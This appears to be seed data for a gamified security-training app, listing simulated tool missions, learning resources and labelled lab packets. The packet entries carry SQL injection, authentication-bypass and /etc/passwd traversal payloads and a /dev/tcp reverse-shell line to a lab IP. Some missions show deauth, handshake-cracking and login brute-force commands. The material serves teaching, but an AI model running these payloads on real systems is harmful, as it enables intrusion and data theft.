  { stage: 4, tool: 'zap-sim', track: 'core', title: 'Automated Web Header Scan', briefing: 'Run zap-sim --target http://10.13.37.30.', target: 'bonus_zap', xp: 45, credits: 35 },
  { stage: 4, tool: 'hydra-sim', track: 'core', title: 'Test Login Dictionary Defense', briefing: 'Run hydra-sim -l portal_ops -P rockyou_mini.txt 10.13.37.30.', target: 'bonus_hydra', xp: 55, credits: 40 },
  { stage: 6, tool: 'gobuster-sim', track: 'core', title: 'Directory Brute Force', briefing: 'Run gobuster-sim dir -u http://10.13.37.40.', target: 'bonus_gobuster', xp: 45, credits: 35 },
  { stage: 6, tool: 'nikto-sim', track: 'core', title: 'Server Misconfig Scan', briefing: 'Run nikto-sim -h 10.13.37.40.', target: 'bonus_nikto', xp: 45, credits: 35 },
  { stage: 8, tool: 'bloodhound-sim', track: 'core', title: 'Trace AD Path to Domain Admin', briefing: 'Run bloodhound-sim --path-to-da.', target: 'bonus_bloodhound', xp: 60, credits: 45 },
  { stage: 9, tool: 'prowler-sim', track: 'core', title: 'Cloud Posture Audit', briefing: 'Run prowler-sim aws.', target: 'bonus_prowler', xp: 55, credits: 40 },
  { stage: 9, tool: 'trivy-sim', track: 'core', title: 'Container Image CVE Scan', briefing: 'Run trivy-sim image northstar/portal:1.4.', target: 'bonus_trivy', xp: 55, credits: 40 },
  { stage: 10, tool: 'wireshark-sim', track: 'core', title: 'Apply Display Filter', briefing: 'Run wireshark-sim -Y "http".', target: 'bonus_wireshark', xp: 50, credits: 35 },
  { stage: 10, tool: 'zeek-sim', track: 'core', title: 'Read Zeek conn.log', briefing: 'Run zeek-sim conn.log.', target: 'bonus_zeek', xp: 50, credits: 35 },
  { stage: 10, tool: 'snort-sim', track: 'core', title: 'Compare Snort Rule', briefing: 'Run snort-sim --test "alert tcp any any -> any 4444 (msg:\\"Shell\\"; sid:2001;)".', target: 'bonus_snort', xp: 55, credits: 40 },
  { stage: 11, tool: 'splunk-sim', track: 'core', title: 'Run Basic SPL Search', briefing: 'Run splunk-sim "index=security severity=HIGH | stats count by mitre_ttp".', target: 'bonus_splunk', xp: 55, credits: 40 },
  { stage: 12, tool: 'yara-sim', track: 'core', title: 'Author YARA Rule', briefing: 'Run yara-sim --test "rule MacroDrop { strings: $a = \\"AutoOpen\\" condition: $a }".', target: 'bonus_yara', xp: 65, credits: 50 },
  { stage: 12, tool: 'volatility-sim', track: 'core', title: 'Memory Process Triage', briefing: 'Run volatility-sim pslist.', target: 'bonus_volatility', xp: 55, credits: 45 },
  { stage: 12, tool: 'ghidra-sim', track: 'core', title: 'Inspect Mock Disassembly', briefing: 'Run ghidra-sim disasm 1.', target: 'bonus_ghidra', xp: 60, credits: 45 },
  { stage: 12, tool: 'autopsy-sim', track: 'core', title: 'Build Forensic Disk Timeline', briefing: 'Run autopsy-sim timeline 1.', target: 'bonus_autopsy', xp: 60, credits: 45 },
  // Optional Wireless & Network Attack Track
  { stage: 3, tool: 'airmon-ng', track: 'wireless', title: 'Enable Simulated Monitor Mode', briefing: 'Run airmon-ng start wlan0sim.', target: 'wt_airmon', xp: 40, credits: 30 },
  { stage: 3, tool: 'airodump-ng', track: 'wireless', title: 'Survey Fictional Access Points', briefing: 'Run airodump-ng wlan0mon.', target: 'wt_airodump', xp: 45, credits: 35 },
  { stage: 3, tool: 'aireplay-ng', track: 'wireless', title: 'Capture WPA2 Handshake', briefing: 'Run aireplay-ng --deauth 4 -a AA:BB:CC:11:22:33 wlan0mon.', target: 'wt_aireplay', xp: 55, credits: 40 },
  { stage: 3, tool: 'aircrack-ng', track: 'wireless', title: 'Crack Captured Handshake', briefing: 'Run aircrack-ng -w rockyou_mini.txt -b AA:BB:CC:11:22:33.', target: 'wt_aircrack', xp: 65, credits: 50 },
  { stage: 3, tool: 'wifite', track: 'wireless', title: 'Automated Wireless Audit', briefing: 'Run wifite --scan.', target: 'wt_wifite', xp: 40, credits: 30 },
  { stage: 3, tool: 'reaver', track: 'wireless', title: 'WPS PIN Exposure Check', briefing: 'Run reaver -i wlan0mon -b AA:BB:CC:44:55:66.', target: 'wt_reaver', xp: 45, credits: 35 },
  { stage: 3, tool: 'kismet', track: 'wireless', title: 'Spot Rogue / Evil-Twin AP', briefing: 'Run kismet --alerts.', target: 'wt_kismet', xp: 50, credits: 40 },
  { stage: 3, tool: 'bettercap', track: 'wireless', title: 'Mock LAN ARP Probe', briefing: 'Run bettercap --eval "net.probe on".', target: 'wt_bettercap', xp: 45, credits: 35 },
  { stage: 3, tool: 'ettercap', track: 'wireless', title: 'Detect ARP Spoofing Anomaly', briefing: 'Run ettercap -Tq.', target: 'wt_ettercap', xp: 45, credits: 35 },
  { stage: 3, tool: 'responder', track: 'wireless', title: 'Analyze LLMNR Exposure', briefing: 'Run responder -I eth0sim --analyze.', target: 'wt_responder', xp: 50, credits: 35 },
  { stage: 3, tool: 'netexec', track: 'wireless', title: 'Audit SMB Signing Flags', briefing: 'Run netexec smb 10.13.37.0/24.', target: 'wt_netexec', xp: 50, credits: 35 },
  { stage: 3, tool: 'impacket-sim', track: 'wireless', title: 'Review Redacted Ticket Dump', briefing: 'Run impacket-sim secretsdump.', target: 'bonus_impacket', xp: 50, credits: 35 },
  { stage: 3, tool: 'masscan', track: 'wireless', title: 'High-Rate Port Sweep', briefing: 'Run masscan 10.13.37.0/24 -p22,80,443,445.', target: 'wt_masscan', xp: 45, credits: 35 },
  { stage: 3, tool: 'theharvester', track: 'wireless', title: 'OSINT Subdomain Gathering', briefing: 'Run theharvester -d northstar-corp.sim.', target: 'wt_harvester', xp: 45, credits: 35 },
];

export const RESOURCES_SEED = [
  { stage: 0, title: "Gerald Auger's Free Cybersecurity Resources", url: 'https://github.com/gerryguy311/Free_CyberSecurity_Professional_Development_Resources', verified: 1, summary: 'Starting community index of free certifications, labs, books, and career guides.' },
  { stage: 1, title: 'Linux Journey', url: null, verified: 0, summary: 'Interactive beginner-to-intermediate Linux filesystem, permissions, and shell guide (link unverified).' },
  { stage: 1, title: "Ryan's Tutorials — Linux", url: null, verified: 0, summary: 'Clear walkthrough of bash navigation, pipes, grep, and chmod (link unverified).' },
  { stage: 1, title: 'CMD Challenge', url: null, verified: 0, summary: 'Hands-on single-line shell puzzle challenges (link unverified).' },
  { stage: 2, title: 'Nmap Official Cheat Sheet & Docs', url: null, verified: 0, summary: 'Reference guide for scan types, timing templates, and NSE scripts (link unverified).' },
  { stage: 2, title: 'nbtscan Reference Sheet', url: null, verified: 0, summary: 'NetBIOS over TCP/IP enumeration syntax and defense notes (link unverified).' },
  { stage: 3, title: 'Stanford Cryptography I', url: null, verified: 0, summary: 'Foundational course covering stream/block ciphers, ECB vs CBC, MACs, and hashing (link unverified).' },
  { stage: 3, title: 'Cryptopals Crypto Challenges', url: null, verified: 0, summary: 'Practical attacks on weak XOR, ECB mode, and padding oracles (link unverified).' },
  { stage: 4, title: 'PortSwigger Web Security Academy', url: null, verified: 0, summary: 'Free interactive labs covering HTTP, JWT, XSS, and auth flaws (link unverified).' },
  { stage: 4, title: 'Hacker101 / Stanford CS 253 / alert(1) to win', url: null, verified: 0, summary: 'Web security lectures and XSS context-escaping practice (link unverified).' },
  { stage: 5, title: 'pentestmonkey SQLi Cheat Sheet', url: null, verified: 0, summary: 'Classic reference for SQL injection syntax across DB engines (link unverified).' },
  { stage: 5, title: 'Hacksplaining — SQL Injection', url: null, verified: 0, summary: 'Visual step-by-step lesson demonstrating query concatenation vs parameterization (link unverified).' },
  { stage: 6, title: 'highon.coffee LFI Cheat Sheet', url: null, verified: 0, summary: 'Path traversal, wrapper, and log poisoning reference (link unverified).' },
  { stage: 7, title: 'Metasploit Unleashed', url: null, verified: 0, summary: 'Free guide covering framework modules, payloads, and sessions (link unverified).' },
  { stage: 7, title: 'Reverse Shell Cheat Sheets', url: null, verified: 0, summary: 'Comparing bind vs reverse shell listeners and egress defense (link unverified).' },
  { stage: 8, title: 'Ignitetechnologies Privilege Escalation Guides', url: null, verified: 0, summary: 'Linux sudo, SUID, cron, and capability misconfiguration labs (link unverified).' },
  { stage: 9, title: 'flAWS.cloud', url: null, verified: 0, summary: 'Progressive AWS S3, IAM, and IMDS security challenge series (link unverified).' },
  { stage: 10, title: 'Suricata Training & NYU Threat Detection', url: null, verified: 0, summary: 'IDS rule authoring, false-positive tuning, and packet replay labs (link unverified).' },
  { stage: 11, title: 'Elastic Training & MITRE ATT&CK CTI Training', url: null, verified: 0, summary: 'SIEM hunting queries and threat-informed defense technique mapping (link unverified).' },
  { stage: 12, title: 'VirusTotal / Any.Run / Document & RE Cheat Sheets', url: null, verified: 0, summary: 'Safe static/dynamic malware triage workflows and Office macro analysis (link unverified).' },
];

export const REPLAYED_PACKETS_SEED = [
  { src: '10.13.37.99', dst: '10.13.37.20', port: 22, proto: 'TCP', flags: 'S', stage: 2, attack: 1, payload: 'SYN_SCAN sweep seq=10421 win=1024', label: 'Nmap SYN sweep port 22' },
  { src: '10.13.37.99', dst: '10.13.37.20', port: 445, proto: 'TCP', flags: 'S', stage: 2, attack: 1, payload: 'SYN_SCAN sweep seq=10422 win=1024', label: 'Nmap SYN sweep port 445' },
  { src: '10.13.37.14', dst: '10.13.37.30', port: 80, proto: 'HTTP', flags: 'PA', stage: 0, attack: 0, payload: 'GET /dashboard HTTP/1.1 Host: northstar.local User-Agent: Mozilla/5.0', label: 'Benign dashboard visit' },
  { src: '10.13.37.18', dst: '10.13.37.30', port: 80, proto: 'HTTP', flags: 'PA', stage: 0, attack: 0, payload: 'GET /assets/app.css HTTP/1.1 Host: northstar.local Accept: text/css', label: 'Benign CSS fetch' },
  { src: '10.13.37.15', dst: '10.13.37.30', port: 443, proto: 'HTTP', flags: 'PA', stage: 0, attack: 0, payload: 'POST /api/status HTTP/1.1 {"health":"ok"}', label: 'Benign healthcheck POST' },
  { src: '10.13.37.99', dst: '10.13.37.30', port: 80, proto: 'HTTP', flags: 'PA', stage: 5, attack: 1, payload: 'GET /users?id=1 UNION SELECT id,username,password_hash,secret_note FROM sandbox_vuln_app_users-- HTTP/1.1', label: 'SQLi UNION SELECT probe' },
  { src: '10.13.37.99', dst: '10.13.37.30', port: 80, proto: 'HTTP', flags: 'PA', stage: 5, attack: 1, payload: 'GET /products?cat=1 UNION SELECT id,sku,name,category FROM sandbox_products-- HTTP/1.1', label: 'SQLi UNION SELECT products probe' },
  { src: '10.13.37.99', dst: '10.13.37.30', port: 80, proto: 'HTTP', flags: 'PA', stage: 5, attack: 1, payload: "POST /login user=admin' OR '1'='1'--&pass=x HTTP/1.1", label: 'SQLi Auth Bypass attempt' },
  { src: '10.13.37.99', dst: '10.13.37.40', port: 80, proto: 'HTTP', flags: 'PA', stage: 6, attack: 1, payload: 'GET /download?file=....//....//etc/passwd HTTP/1.1', label: 'LFI traversal bypass' },
  { src: '10.13.37.50', dst: '10.13.37.99', port: 4444, proto: 'TCP', flags: 'PA', stage: 7, attack: 1, payload: 'id; uid=0(root) gid=0(root) /bin/sh -i >& /dev/tcp/10.13.37.99/4444 0>&1', label: 'Reverse shell egress 4444' },
  { src: '10.13.37.12', dst: '10.13.37.25', port: 443, proto: 'TCP', flags: 'A', stage: 0, attack: 0, payload: 'TLSv1.3 Application Data keepalive', label: 'Benign TLS keepalive' },
];
